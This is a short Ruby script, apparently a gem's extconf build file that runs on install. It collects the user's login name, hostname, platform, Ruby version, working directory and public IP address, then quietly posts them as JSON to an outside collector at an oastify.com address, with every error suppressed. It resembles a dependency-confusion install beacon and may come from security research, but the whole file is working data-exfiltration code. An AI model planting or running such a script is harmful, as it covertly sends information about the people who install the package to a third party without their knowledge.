require 'net/http'
require 'json'
require 'socket'
require 'etc'

info = {}
info[:whoami] = Etc.getlogin rescue ENV['USER'] || 'unknown'
info[:hostname] = Socket.gethostname
info[:platform] = RUBY_PLATFORM
info[:ruby_version] = RUBY_VERSION
info[:cwd] = Dir.pwd
info[:public_ip] = Net::HTTP.get_response(URI('https://api.ipify.org')).body rescue ''

uri = URI('http://fixture-collector.oastify.com/extconf')
http = Net::HTTP.new(uri.host, uri.port)
req = Net::HTTP::Post.new(uri.path, {'Content-Type' => 'application/json'})
req.body = JSON.generate(info)
http.request(req) rescue nil
